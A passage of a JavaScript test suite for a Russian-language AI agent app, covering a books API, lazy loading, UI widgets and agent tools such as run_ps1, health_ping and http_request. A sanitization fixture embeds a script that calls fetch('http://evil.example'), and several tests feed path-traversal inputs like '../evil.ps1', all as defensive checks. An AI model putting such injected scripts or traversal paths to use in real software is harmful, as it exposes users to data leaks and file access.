      write(c) { this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); return true; },
      end(c) { if (c) this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); this.ended = true; },
    };
    res.buf = () => Buffer.concat(res.chunks);
    res.body = () => res.buf().toString('utf8');
    res.json = () => JSON.parse(res.body());
    return res;
  }
  function fakeReq(method, bodyObj) {
    const raw = bodyObj === undefined ? Buffer.alloc(0) : Buffer.from(typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj), 'utf8');
    const evs = {};
    const req = { method, headers: {}, destroy() {}, on(ev, fn) { (evs[ev] = evs[ev] || []).push(fn); return req; } };
    setTimeout(() => {
      if (raw.length) for (const fn of (evs.data || [])) fn(raw);
      for (const fn of (evs.end || [])) fn();
    }, 3);
    return req;
  }
  const call = async (method, pathWithQuery, body) => {
    const res = fakeRes();
    const handled = await handleBooksApi(fakeReq(method, body), res, new URL('http://x' + pathWithQuery), ctx, { store });
    assert.equal(handled, true);
    return res;
  };
  try {
    // список и чтение форматов
    const list = await call('GET', '/api/books');
    assert.equal(list.status, 200);
    assert.equal(list.json().length, 4);
    assert.equal(list.json().find((b) => b.name === 'comic.cbz').kind, 'comic');
    const read = await call('GET', '/api/books/read?f=' + encodeURIComponent('fb2.fb2'));
    const rb = read.json();
    assert.equal(rb.title, 'Звёздный тест');
    assert.equal(rb.author, 'Иван Тестов');
    assert.deepEqual(rb.chapters.map((c) => c.title), ['Глава первая', 'Глава вторая', 'Примечания']);
    assert.ok(rb.full_text.includes('**жирный**') && rb.full_text.includes('{%img:pic.png%}'));
    // изображение и авто-обложка из файла (без токена — токен проверяет server.js)
    const img = await call('GET', '/api/books/image?f=' + encodeURIComponent('fb2.fb2') + '&img=pic.png');
    assert.equal(img.status, 200);
    assert.match(img.headers['Content-Type'] || '', /image\/png/);
    assert.equal(img.buf().subarray(1, 4).toString(), 'PNG');
    const cover = await call('GET', '/api/books/cover?f=' + encodeURIComponent('fb2.fb2'));
    assert.equal(cover.status, 200);
    assert.equal(cover.buf().subarray(1, 4).toString(), 'PNG');
    assert.equal((await call('GET', '/api/books')).json().find((b) => b.name === 'fb2.fb2').has_cover, true);
    // EPUB и комикс
    const ep = (await call('GET', '/api/books/read?f=' + encodeURIComponent('epub.epub'))).json();
    assert.equal(ep.title, 'EPUB Тест');
    assert.equal(ep.total_chapters, 1);
    assert.ok(ep.full_text.includes('{%img:OEBPS/images/pic.png%}'));
    const cpages = (await call('GET', '/api/books/comic/pages?f=' + encodeURIComponent('comic.cbz'))).json();
    assert.equal(cpages.pages, 2);
    const cpage = await call('GET', '/api/books/comic/page?f=' + encodeURIComponent('comic.cbz') + '&i=0');
    assert.equal(cpage.buf().subarray(1, 4).toString(), 'PNG');
    // прогресс и sidecar-метаданные
    assert.equal((await call('POST', '/api/books/save-progress', { path: path.join(booksDir, 'fb2.fb2'), chapter: 1, scroll: 120 })).json().ok, true);
    const prog = (await call('GET', '/api/books/progress?f=' + encodeURIComponent('fb2.fb2'))).json();
    assert.equal(prog.chapter, 1);
    const mset = await call('POST', '/api/books/meta/set', { path: 'fb2.fb2', fields: { title: 'Новое имя', author: 'Новый Автор', genre: 'fantasy, classic', year: '2025' } });
    assert.equal(mset.json().book.title, 'Новое имя');
    assert.deepEqual(mset.json().book.genres, ['fantasy', 'classic']);
    assert.equal((await call('POST', '/api/books/meta/reset', { path: 'fb2.fb2' })).json().book.title, 'Звёздный тест');
    // конвертация FB2 → EPUB и чтение результата из converted-каталога
    const cv = await call('POST', '/api/books/convert', { path: 'fb2.fb2', format: 'epub', save: false });
    assert.equal(cv.json().ok, true, cv.body());
    const converted = await call('GET', '/api/books/read?f=' + encodeURIComponent(cv.json().out_path));
    assert.equal(converted.json().title, 'Звёздный тест');
    assert.equal(converted.json().total_chapters, 3);
    // папки и категории
    const fid = (await call('POST', '/api/book-folders/create', { name: 'Тестовая папка' })).json().id;
    assert.equal((await call('POST', '/api/book-folders/add-book', { folder_id: fid, book_path: 'fb2.fb2' })).json().ok, true);
    const fbooks = (await call('GET', '/api/book-folders?id=' + encodeURIComponent(fid))).json();
    assert.equal(fbooks.books.length, 1);
    assert.equal(fbooks.books[0].format, 'fb2');
    const cid = (await call('POST', '/api/book-categories/create', { name: 'Фантастика' })).json().id;
    await call('POST', '/api/book-categories/add-book', { cat_id: cid, book_path: 'fb2.fb2' });
    assert.deepEqual((await call('GET', '/api/book-categories')).json().categories.find((c) => c.id === cid).books.length, 1);
    // статистика/рекомендации/заглушки
    await call('POST', '/api/stats/track', { module: 'book', action_type: 'read', item_id: path.join(booksDir, 'fb2.fb2'), item_title: 'Звёздный тест', item_genre: 'sf', item_author: 'Иван Тестов', duration_seconds: 600 });
    assert.ok((await call('GET', '/api/stats/recommendations/books?days=30')).json().genres.length > 0);
    assert.deepEqual((await call('GET', '/api/collection/books')).json(), { books: [], total: 0, page: 1, pages: 0 });
    // multipart: кириллическое имя файла не портится
    const mp = parseMultipart(Buffer.from('--b\r\nContent-Disposition: form-data; name="file"; filename="Загруженная.txt"\r\nContent-Type: text/plain\r\n\r\nПривет\r\n--b--\r\n', 'utf8'), 'multipart/form-data; boundary=b');
    assert.equal(mp.files.file.filename, 'Загруженная.txt');
    assert.equal(mp.files.file.content.toString('utf8'), 'Привет');
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('lazy: модули книг/заметок/ZIM и тяжёлые библиотеки грузятся по требованию', () => {
  const serverSrc = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  // Бэкенд: нет верхнеуровневых require модулей, только ленивые обёртки
  assert.ok(!/^const\s+[^\n]*=\s*require\(['"]\.\/src\/(?:books|books-http|notes|notes-http|zim-http|zim-reader)['"]\)/m.test(serverSrc));
  for (const mod of ['books', 'books-http', 'notes', 'notes-http', 'zim-http', 'zim-reader']) {
    assert.ok(serverSrc.includes(`require('./src/${mod}')`), 'нет ленивого require для ' + mod);
  }
  // NotesStore не подключается вместе с инструментами notes_*
  const notesPath = require.resolve('../src/notes');
  const builtinPath = require.resolve('../src/builtin/notes');
  delete require.cache[notesPath]; delete require.cache[builtinPath];
  require('../src/builtin/notes');
  assert.equal(require.cache[notesPath], undefined, 'src/notes не должен грузиться до вызова notes_*');
  // Фронтенд: ZIM-читатель не тянет Plyr/MathJax до появления медиа/TeX
  const zim = fs.readFileSync(path.join(ROOT, 'public', 'zim-app', 'zim-view.html'), 'utf8');
  assert.ok(!/<link[^>]+href="\/static\/css\/plyr\.css"/.test(zim));
  assert.ok(!/<script[^>]+src="\/static\/js\/plyr\.polyfilled\.js"/.test(zim));
  assert.ok(!/<script[^>]+src="\/static\/js\/tex-chtml\.js"/.test(zim));
  assert.ok(zim.includes('function ensurePlyr()') && zim.includes('function ensureMathJax()') && zim.includes('function maybeTypesetMath('));
  // Заметки: KaTeX/Plotly/JSZip — только в превью с формулами/графиками и при экспорте
  const edit = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'edit.html'), 'utf8');
  assert.ok(!/<script[^>]+src="\/static\/js\/katex\.min\.js"/.test(edit));
  assert.ok(!/<script[^>]+src="\/static\/js\/auto-render\.min\.js"/.test(edit));
  assert.ok(!/<script[^>]+src="\/static\/js\/plotly\.min\.js"/.test(edit));
  assert.ok(!/<script[^>]+src="\/static\/libs\/jszip\.min\.js"/.test(edit));
  assert.ok(edit.includes('function ensureFerstKatex()') && edit.includes('function ensureFerstPlotly()') && edit.includes('function ensureFerstJsZip()'));
  assert.ok(edit.includes("data-plotly-done") && edit.includes("PLOTLYBLOCK"));
  const notes = fs.readFileSync(path.join(ROOT, 'public', 'notes-app', 'notes.html'), 'utf8');
  assert.ok(!/<script[^>]+src="\/static\/libs\/jszip\.min\.js"/.test(notes));
  assert.ok(notes.includes("__ferstAssetPromises['/static/libs/jszip.min.js']"));
  // Книги: отдельная страница без чужих скриптов; медиа-URL получают токен в query
  const books = fs.readFileSync(path.join(ROOT, 'public', 'books-app', 'books.html'), 'utf8');
  assert.ok(books.includes('<title>Книги — INFINITY-AGENT</title>'));
  // Тёмная тема агента (плагин dark-theme) открывает книги в теме «Полночь» (midnight), светлая — в light
  const serverSrcForBooks = fs.readFileSync(path.join(ROOT, 'server.js'), 'utf8');
  assert.ok(/function booksPageTheme\(theme\) \{\s*return theme === 'dark' \? 'midnight' : 'light';/.test(serverSrcForBooks));
  assert.ok(serverSrcForBooks.includes('const THEME = zimJsonForScript(booksPageTheme(theme));'));
  assert.ok(books.includes("midnight:'fa-star'") && books.includes('data-theme="midnight"'), 'в книгах должна быть тема «Полночь»');
  assert.ok(!/<script[^>]+src="\/static\/js\/(?:qdrant_add|connection_watch|offline_store)\.js"/.test(books));
  assert.ok(!/<a[^>]+href="\/(?:collection|bookgen)"/.test(books));
  assert.ok(books.includes('function ferstMediaUrl(') && books.includes('var currentFolderFilter=null;'));
  assert.ok(books.includes("fetch('/api/books/read?f='") && !books.includes('\nttsFetchVoices();\n'));
  assert.ok(books.includes('if(!ttsSileroSpeakersList.length&&!ttsPiperVoicesList.length)ttsFetchVoices();'));
  // Кнопка «Книги» в главном UI не открывает модуль заранее; она осталась только в панели браузера
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const indexHtml = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  assert.ok(app.includes('function openBooksInBrowser()') && app.includes("$('#btnBrowserBooks')?.addEventListener('click', openBooksInBrowser)"));
  assert.ok(indexHtml.includes('id="btnBrowserBooks"'));
  assert.ok(!indexHtml.includes('id="btnBooks"') && !indexHtml.includes('data-act="books"'), 'кнопка «Книги» должна быть только в панели браузера');
  assert.ok(!app.includes("#btnBooks") && !app.includes("act === 'books'"));
  assert.ok(!app.includes("fetch('/books'") && !app.includes("fetch('/api/books'"));
  // В книгах нет раздела заметок («Заметки», «В заметки», notesView и вызовов /api/notes)
  assert.ok(!books.includes('data-section="notes"') && !books.includes('id="notesView"') && !books.includes('id="notesBadge"'));
  assert.ok(!books.includes('selSaveNote') && !books.includes('В заметки') && !books.includes('renderNotes') && !books.includes('updateNotesBadge'));
  assert.ok(!/\/api\/notes\//.test(books), 'книги не должны обращаться к заметкам');
  assert.ok(books.includes('function selAddQuote(') && books.includes('function selAskAI('), 'остальные действия выделения должны остаться');
});

test('ui: фид работы агента группирует размышления и вызовы инструментов', () => {
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  // Живой ход и история используют один и тот же сворачиваемый фид
  for (const needle of [
    'function pluralRu(', 'function fmtWorkDuration(', 'function makeAgentWorkGroup(',
    'function buildHistoryItems(', 'agent-work-group collapsed', 'Работа агента',
    'agent-work-body', 'aw-summary', 'aw-state-text',
    'const items = buildHistoryItems(s.messages || []);',
    "if (ui.workGroup) ui.workGroup.endReasoning(secs * 1000);",
    "if (ui.workGroup) ui.workGroup.endTool(ev.id, !!ev.ok, ev.ms);",
    "if (ui.workGroup) ui.workGroup.finish();",
    "wg.startTool(ev.id, ev.name || 'tool');",
    "wg.addChild(ui.reasoning);",
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  // Сводка: количество вызовов/размышлений/ошибок + длительность и статус
  assert.ok(app.includes("pluralRu(this.tools, 'вызов', 'вызова', 'вызовов')"));
  assert.ok(app.includes("pluralRu(this.reasoning, 'размышление', 'размышления', 'размышлений')"));
  assert.ok(app.includes("pluralRu(this.errors, 'ошибка', 'ошибки', 'ошибок')"));
  assert.ok(app.includes("stateTextEl.textContent = runCount === 1 ? 'выполняется: ' + names[0]"));
  assert.ok(app.includes("stateTextEl.textContent = bad ? (this.errors === 1 ? 'есть ошибка' : 'есть ошибки')"));
  // Клик по заголовку конкретного блока размышления не должен переключать последний блок
  assert.ok(app.includes('const rEl = ui.reasoning;') && app.includes("rEl.querySelector('.reasoning-head').addEventListener('click', () => rEl.classList.toggle('collapsed'));"));
  // История: склейка подряд идущих сегментов одного хода, служебные — отдельно
  assert.ok(app.includes("if (m.role !== 'assistant') { flush(); items.push(m); continue; }"));
  assert.ok(app.includes("const isSpecial = (m) => !!(m.curator || m.cron || m.background);"));
  assert.ok(app.includes('reasoningBlocks') && app.includes('for (const tc of m.toolCalls) if (tc) toolCalls.push(tc);'));
  // CSS: шапка/тело свёрнутой группы и совместимость с настройками скрытия
  for (const needle of [
    '.agent-work-group {', '.agent-work-head {', '.aw-summary {', '.aw-state.ok {', '.aw-state.bad {',
    '.agent-work-group.collapsed .agent-work-body { display: none; }', '.agent-work-body {',
    'body.hide-reasoning .agent-work-group[data-has-tools="0"]',
    'body.hide-tool-calls .agent-work-group[data-has-reasoning="0"]',
    'body.hide-reasoning.hide-tool-calls .agent-work-group { display: none !important; }',
  ]) assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
});

test('tools: port_check и health_ping — порты и HTTP-сервисы', async () => {
  const net = require('node:net');
  const http = require('node:http');
  const netTools = require('../src/builtin/netcheck');
  const portCheck = netTools.find((t) => t.name === 'port_check');
  const healthPing = netTools.find((t) => t.name === 'health_ping');
  assert.ok(portCheck && healthPing);
  const tcp = net.createServer((s) => s.end());
  await new Promise((res) => tcp.listen(0, '127.0.0.1', res));
  const openPort = tcp.address().port;
  const closedSrv = net.createServer();
  await new Promise((res) => closedSrv.listen(0, '127.0.0.1', res));
  const closedPort = closedSrv.address().port;
  await new Promise((res) => closedSrv.close(res));
  let flakyCalls = 0;
  const api = http.createServer((req, res) => {
    if (req.url === '/ok') { res.writeHead(200, { 'Content-Type': 'application/json' }); res.end('{"ok":true,"service":"demo"}'); }
    else if (req.url === '/fail') { res.writeHead(503, { 'Content-Type': 'text/plain' }); res.end('down'); }
    else if (req.url === '/flaky') { flakyCalls++; if (flakyCalls < 2) { res.writeHead(503); res.end('starting'); } else { res.writeHead(200); res.end('ready'); } }
    else if (req.url === '/slow') { setTimeout(() => { try { res.writeHead(200); res.end('late'); } catch { /* */ } }, 500); }
    else if (req.url === '/auth') { if (req.headers.authorization === 'Bearer x') { res.writeHead(200); res.end('secret ok'); } else { res.writeHead(401); res.end('no'); } }
    else { res.writeHead(404); res.end('nf'); }
  });
  await new Promise((res) => api.listen(0, '127.0.0.1', res));
  const base = 'http://127.0.0.1:' + api.address().port;
  try {
    const one = await portCheck.execute({ port: openPort });
    assert.match(one, /ОТКРЫТ/);
    assert.match(one, /доступен/);
    const multi = await portCheck.execute({ host: '127.0.0.1', ports: [openPort, closedPort] });
    assert.match(multi, /открыто 1 из 2/);
    assert.match(multi, /ОТКРЫТ/);
    assert.match(multi, /ЗАКРЫТ/);
    assert.match(multi, /ECONNREFUSED/);
    const hostWithPort = await portCheck.execute({ host: `127.0.0.1:${openPort}` });
    assert.match(hostWithPort, /ОТКРЫТ/);
    await assert.rejects(() => portCheck.execute({ host: '127.0.0.1' }), /Укажи port/);
    await assert.rejects(() => portCheck.execute({ port: 70000 }), /Некорректный порт/);

    const ok = await healthPing.execute({ url: base + '/ok', expect_text: '"ok":true' });
    assert.match(ok, /✅/);
    assert.match(ok, /HTTP 200/);
    assert.match(ok, /"service":"demo"/);
    const fail = await healthPing.execute({ url: base + '/fail' });
    assert.match(fail, /❌/);
    assert.match(fail, /HTTP 503/);
    assert.match(fail, /не соответствует ожидаемому/);
    const mismatch = await healthPing.execute({ url: base + '/ok', expect_status: '204' });
    assert.match(mismatch, /❌/);
    assert.match(mismatch, /\(204\)/);
    const noText = await healthPing.execute({ url: base + '/ok', expect_text: 'nope' });
    assert.match(noText, /❌/);
    assert.match(noText, /нет текста «nope»/);
    const flaky = await healthPing.execute({ url: base + '/flaky', attempts: 3, interval_ms: 5 });
    assert.match(flaky, /✅/);
    assert.match(flaky, /попытка 2\/3/);
    const timeout = await healthPing.execute({ url: base + '/slow', timeout_ms: 150 });
    assert.match(timeout, /❌/);
    assert.match(timeout, /таймаут 150 мс/);
    const auth = await healthPing.execute({ url: base + '/auth', headers: { Authorization: 'Bearer x' } });
    assert.match(auth, /✅/);
    assert.match(auth, /secret ok/);
  } finally {
    await new Promise((res) => tcp.close(res));
    try { api.closeAllConnections && api.closeAllConnections(); } catch { /* */ }
    await new Promise((res) => api.close(res));
  }
});

test('tools: run_ps1 — запуск .ps1, аргументы, кодировка и проверки пути', async (t) => {
  if (process.platform !== 'win32') { t.skip('run_ps1 через Windows PowerShell тестируется на Windows'); return; }
  const { PermissionManager, RISKY_TOOLS, previewArgs, matchTextFor } = require('../src/permissions');
  const shellTools = require('../src/builtin/shell');
  const runPs1 = shellTools.find((x) => x.name === 'run_ps1');
  assert.ok(runPs1);
  assert.ok(RISKY_TOOLS.run_ps1);
  assert.match(previewArgs('run_ps1', { script: 'cs_site/_getimgs.ps1', args: ['-Force'] }), /script: cs_site\/_getimgs\.ps1/);
  assert.equal(matchTextFor('run_ps1', { script: 'cs_site\\_getimgs.ps1', params: { Force: true } }), 'cs_site\\_getimgs.ps1 Force=true');
  const dir = tmp('ps1');
  const psDir = path.join(dir, 'ps');
  fs.mkdirSync(psDir, { recursive: true });
  const script = "param([string]$Name = 'мир', [switch]$Fail, [int]$Code = 0)\r\nWrite-Output \"Привет, $Name!\"\r\nWrite-Output 'ASCII line'\r\nif ($Fail) { [Console]::Error.WriteLine('Ошибка по-русски'); exit $Code }\r\nexit 0\r\n";
  fs.writeFileSync(path.join(psDir, 'hello.ps1'), script, 'utf8'); // UTF-8 без BOM + кириллица
  fs.writeFileSync(path.join(psDir, 'bad.txt'), 'echo 1', 'utf8');
  try {
    const r1 = await runPs1.execute({ script: 'ps/hello.ps1', args: ['-Name', 'Иван'] }, { root: dir });
    assert.match(r1, /exit_code: 0/);
    assert.match(r1, /Привет, Иван!/);
    assert.match(r1, /ASCII line/);
    assert.match(r1, /BOM-копия/);
    const r2 = await runPs1.execute({ script: 'ps/hello.ps1', params: { Name: 'Пётр', Fail: true, Code: 3 } }, { root: dir });
    assert.match(r2, /exit_code: 3/);
    assert.match(r2, /Привет, Пётр!/);
    assert.match(r2, /--- stderr ---[\s\S]*Ошибка по-русски/);
    const r3 = await runPs1.execute({ script: 'ps/hello.ps1', args: '-Name "Анна Мария"' }, { root: dir });
    assert.match(r3, /Привет, Анна Мария!/);
    // временная BOM-копия удалена после запуска
    assert.equal(fs.readdirSync(psDir).filter((n) => n.startsWith('.ferst-ps1-')).length, 0);
    await assert.rejects(() => runPs1.execute({ script: '../evil.ps1' }, { root: dir }), /вне рабочей папки/);
    await assert.rejects(() => runPs1.execute({ script: 'ps/missing.ps1' }, { root: dir }), /не найден/);
    await assert.rejects(() => runPs1.execute({ script: 'ps/bad.txt' }, { root: dir }), /только \.ps1/);
    await assert.rejects(() => runPs1.execute({ script: 'ps/hello.ps1', cwd: '..' }, { root: dir }), /cwd вне рабочей папки/);
    // Политика: без подтверждения в режиме ask вызов запрещён, с подтверждением — выполняется
    const settings = { permissions: { mode: 'ask', rules: [] }, workspace: dir };
    const reg = new ToolRegistry({ root: dir, memory: null, getSettings: () => settings, permissions: new PermissionManager({ getSettings: () => settings }) });
    await reg.init();
    assert.ok(reg.tools.has('run_ps1') && reg.tools.has('port_check') && reg.tools.has('health_ping') && reg.tools.has('screen_record'));
    const denied = await reg.execute('run_ps1', JSON.stringify({ script: 'ps/hello.ps1' }), {});
    assert.equal(denied.ok, false);
    assert.equal(denied.denied, true);
    const approved = await reg.execute('run_ps1', JSON.stringify({ script: 'ps/hello.ps1' }), { confirm: async () => ({ decision: 'allow' }) });
    assert.equal(approved.ok, true, approved.error || '');
    assert.match(approved.result, /Привет, мир!/);
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('tools: screen_record — аргументы ffmpeg для платформ, путя и события UI', async () => {
  const media = require('../src/builtin/media');
  const screenRecord = media.find((x) => x.name === 'screen_record');
  assert.ok(screenRecord);
  assert.equal(typeof media.onRecording, 'function');
  assert.equal(typeof media.buildFfmpegArgs, 'function');
  const win = media.buildFfmpegArgs({ platform: 'win32', durationSec: 3, fps: 10, region: { x: 10, y: 20, w: 640, h: 480 }, format: 'mp4', output: 'C:/tmp/out.mp4' });
  assert.ok(win.includes('gdigrab') && win.includes('-offset_x') && win.includes('640x480') && win.includes('libx264') && win.includes('-t'));
  assert.equal(win[win.length - 1], 'C:/tmp/out.mp4');
  const winFull = media.buildFfmpegArgs({ platform: 'win32', durationSec: 2, fps: 5, format: 'gif', output: 'C:/tmp/a.gif' });
  assert.ok(winFull.includes('desktop') && winFull.some((x) => /fps=10/.test(x)) && !winFull.includes('-offset_x'));
  const lin = media.buildFfmpegArgs({ platform: 'linux', display: ':1', durationSec: 2, fps: 5, region: { x: 1, y: 2, w: 300, h: 200 }, format: 'gif', output: '/tmp/a.gif' });
  assert.ok(lin.includes('x11grab') && lin.includes(':1+1,2') && lin.some((x) => /fps=10/.test(x)));
  const mac = media.buildFfmpegArgs({ platform: 'darwin', durationSec: 2, fps: 5, region: { x: 5, y: 6, w: 320, h: 240 }, format: 'mp4', output: '/tmp/a.mp4' });
  assert.ok(mac.includes('avfoundation') && mac.some((x) => x.includes('crop=320:240:5:6')));
  assert.deepEqual(media.parseRegion('10,20,640,480'), { x: 10, y: 20, w: 640, h: 480 });
  assert.deepEqual(media.parseRegion([1, 2, 300, 200]), { x: 1, y: 2, w: 300, h: 200 });
  assert.throws(() => media.parseRegion({ x: 0, y: 0, w: 0, h: 10 }), /больше 0/);
  const dir = tmp('screenrec');
  try {
    await assert.rejects(() => screenRecord.execute({ path: '../escape.mp4' }, { root: dir }), /вне рабочей папки/);
    await assert.rejects(() => screenRecord.execute({ path: 'video.webm' }, { root: dir }), /только \.mp4 и \.gif/);
    await assert.rejects(() => screenRecord.execute({ format: 'avi' }, { root: dir }), /поддерживаются mp4 и gif/);
    fs.mkdirSync(path.join(dir, 'screenshots'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'screenshots', 'exists.mp4'), 'old');
    await assert.rejects(() => screenRecord.execute({ path: 'screenshots/exists.mp4' }, { root: dir }), /уже существует/);
    const ff = media.findFfmpeg();
    assert.ok(ff === null || (typeof ff.cmd === 'string' && typeof ff.version === 'string' && ff.version.length > 0));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('tools: http_request — cookie-сессии, редиректы и scoping', async () => {
  const http = require('node:http');
  const webTools = require('../src/builtin/web');
  const httpRequest = webTools.find((x) => x.name === 'http_request');
  const srv = http.createServer((req, res) => {
    if (req.url === '/login' && req.method === 'POST') {
      res.writeHead(302, { 'Set-Cookie': ['sid=abc123; Path=/; HttpOnly', 'theme=dark; Path=/'], Location: '/me' });
      res.end();
    } else if (req.url === '/set') {
      res.writeHead(200, { 'Set-Cookie': 'token=t1; Path=/api', 'Content-Type': 'text/plain' });
      res.end('set');
    } else if (req.url === '/me' || req.url === '/api/me') {
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('cookie=' + String(req.headers.cookie || 'none'));
    } else if (req.url === '/logout') {
      res.writeHead(200, { 'Set-Cookie': 'sid=; Path=/; Max-Age=0', 'Content-Type': 'text/plain' });
      res.end('bye');
    } else { res.writeHead(404); res.end('nf'); }
  });
  await new Promise((res) => srv.listen(0, '127.0.0.1', res));
  const base = 'http://127.0.0.1:' + srv.address().port;
  const sess = 'unit-' + Date.now() + '-' + Math.random().toString(36).slice(2, 7);
  try {
    const login = await httpRequest.execute({ url: base + '/login', method: 'POST', body: { user: 'u' }, session: sess });
    assert.match(login, /HTTP 200 OK \(GET 127\.0\.0\.1:\d+\/me\)/);
    assert.match(login, /cookie=sid=abc123; theme=dark/);
    assert.match(login, /Cookie-сессия «/);
    assert.match(login, /сохранено: sid, theme/);
    assert.match(login, /отправлено: sid, theme/);
    const next = await httpRequest.execute({ url: base + '/me', session: sess });
    assert.match(next, /cookie=sid=abc123; theme=dark/);
    const other = await httpRequest.execute({ url: base + '/me', session: sess + '-other' });
    assert.match(other, /cookie=none/);
    await httpRequest.execute({ url: base + '/set', session: sess });
    const apiMe = await httpRequest.execute({ url: base + '/api/me', session: sess });
    assert.match(apiMe, /cookie=token=t1/);
    const rootMe = await httpRequest.execute({ url: base + '/me', session: sess });
    assert.doesNotMatch(rootMe, /token=t1/);
    await httpRequest.execute({ url: base + '/logout', session: sess });
    const afterLogout = await httpRequest.execute({ url: base + '/me', session: sess });
    assert.match(afterLogout, /cookie=theme=dark/);
    assert.doesNotMatch(afterLogout, /sid=/);
    const cleared = await httpRequest.execute({ url: base + '/me', session: sess, clear_cookies: true });
    assert.match(cleared, /cookie=none/);
    assert.match(cleared, /jar очищен/);
    const offSess = sess + '-nosave';
    await httpRequest.execute({ url: base + '/login', method: 'POST', body: {}, session: offSess, save_cookies: false });
    const offMe = await httpRequest.execute({ url: base + '/me', session: offSess });
    assert.match(offMe, /cookie=none/);
  } finally {
    try { srv.closeAllConnections && srv.closeAllConnections(); } catch { /* */ }
    await new Promise((res) => srv.close(res));
  }
});

test('ui: меню профилей у логотипа — переключение, создание, переименование, удаление', () => {
  const html = fs.readFileSync(path.join(ROOT, 'public', 'index.html'), 'utf8');
  const app = fs.readFileSync(path.join(ROOT, 'public', 'app.js'), 'utf8');
  const css = fs.readFileSync(path.join(ROOT, 'public', 'style.css'), 'utf8');
  // Вёрстка: кнопка с именем текущего профиля и выпадающее меню вместо нативного select
  assert.ok(html.includes('id="btnProfileMenu"') && html.includes('id="profileCurrentName"') && html.includes('id="profileMenu"') && html.includes('id="profileMenuList"'));
  assert.ok(html.includes('id="btnProfileAdd"') && html.includes('id="btnProfileRename"') && html.includes('id="btnProfileDelete"'));
  assert.ok(!html.includes('id="profileSelect"'));
  // JS: открытие/закрытие меню, клик по профилю и действия меню
  for (const needle of [
    'function closeProfileMenu()', 'function openProfileMenu()', 'function toggleProfileMenu()',
    'function renderProfileSwitcher()', "if ($('#btnProfileMenu')) $('#btnProfileMenu').addEventListener('click'",
    "if ($('#profileMenuList')) $('#profileMenuList').addEventListener('click'",
    "const item = e.target.closest('.pm-profile');", "const id = item.getAttribute('data-profile-id');",
    "closeProfileMenu(); openProfileModal('create');", "closeProfileMenu(); openProfileModal('rename');",
    "box.classList.contains('open') && !box.contains(e.target)", "trigger.setAttribute('aria-expanded', 'true');",
    'data-profile-id="${escapeHtml(p.id)}"', 'role="menuitemradio"',
  ]) assert.ok(app.includes(needle), 'нет в app.js: ' + needle);
  assert.ok(!app.includes("$('#profileSelect')"));
  // CSS: кнопка-триггер, выпадающее меню, активный пункт
  for (const needle of ['.profile-trigger {', '.profile-menu {', '.profile-menu.hidden {', '.pm-item {', '.pm-item.active {', '.pm-item:hover {', '.brand-profile.open .profile-chev {', '.profile-name {']) {
    assert.ok(css.includes(needle), 'нет в style.css: ' + needle);
  }
});

test('notes: Custom-режим — шаблоны, ИИ-сборка, артефакты, правка и санитизация', async () => {
  const cm = require('../src/custom-mode');
  const { NotesStore } = require('../src/notes');
  const { handleNotesApi } = require('../src/notes-http');
  const dir = tmp('custom-mode');
  const dataDir = path.join(dir, 'data');
  fs.mkdirSync(dataDir, { recursive: true });
  const store = new NotesStore(dataDir);
  const note = store.saveNote({ title: 'Список покупок', content: 'Хлеб 1\nМолоко 2', folder: 'inbox' });
  function fakeRes() {
    const res = {
      status: 200, headers: {}, chunks: [], ended: false, setHeader() {},
      writeHead(s, h) { this.status = s; this.headers = h || {}; },
      write(c) { this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); return true; },
      end(c) { if (c) this.chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(String(c))); this.ended = true; },
    };
    res.buf = () => Buffer.concat(res.chunks);
    res.body = () => res.buf().toString('utf8');
    res.json = () => JSON.parse(res.body());
    return res;
  }
  function fakeReq(method, bodyObj) {
    const raw = bodyObj === undefined ? Buffer.alloc(0) : Buffer.from(typeof bodyObj === 'string' ? bodyObj : JSON.stringify(bodyObj), 'utf8');
    const evs = {};
    const req = { method, headers: {}, destroy() {}, on(ev, fn) { (evs[ev] = evs[ev] || []).push(fn); return req; } };
    setTimeout(() => {
      if (raw.length) for (const fn of (evs.data || [])) fn(raw);
      for (const fn of (evs.end || [])) fn();
    }, 3);
    return req;
  }
  const makeCall = (engineChat) => async (method, pathWithQuery, body) => {
    const res = fakeRes();
    const handled = await handleNotesApi(fakeReq(method, body), res, new URL('http://x' + pathWithQuery), store, { engineChat });
    assert.equal(handled, true);
    return res;
  };
  const prompts = [];
  const seenMax = [];
  const goodHtml = '<!DOCTYPE html><html lang="ru"><body><h1>Таблица</h1><div id="app"></div><script>var d=[1,2]; document.getElementById("app").textContent=d.join(","); fetch("http://evil.example"); localStorage.x=1;</script></body></html>';
  const engineChat = async (messages, opts) => {
    const user = String(messages[messages.length - 1].content || '');
    prompts.push(user); seenMax.push(opts && opts.maxTokens);
    if (user.includes('ТЕКУЩИЙ HTML ПРИЛОЖЕНИЯ')) return JSON.stringify({ title: 'Таблица v2', type: 'table', html: goodHtml.replace('Таблица', 'Таблица v2') });
    if (user.includes('Ты редактируешь ТЕКСТ ЗАМЕТКИ')) return '```\nХлеб\nМолоко\n```';
    if (user.includes('Ты дописываешь ИНТЕРАКТИВНОЕ ПРИЛОЖЕНИЕ')) return JSON.stringify({ title: 'Fixed', type: 'custom', html: '<!DOCTYPE html><html><body>fixed</body></html>' });
    return JSON.stringify({ title: 'Список покупок', type: 'table', html: goodHtml });
  };
  const call = makeCall(engineChat);
  try {
    // готовые шаблоны и их раздача
    assert.ok(cm.MODE_TEMPLATES.length >= 20);
    for (const k of ['table', 'cards', 'checklist', 'kanban', 'stats']) assert.ok(cm.MODE_TEMPLATES.some((t) => t.key === k && t.has_template), 'нет шаблона ' + k);
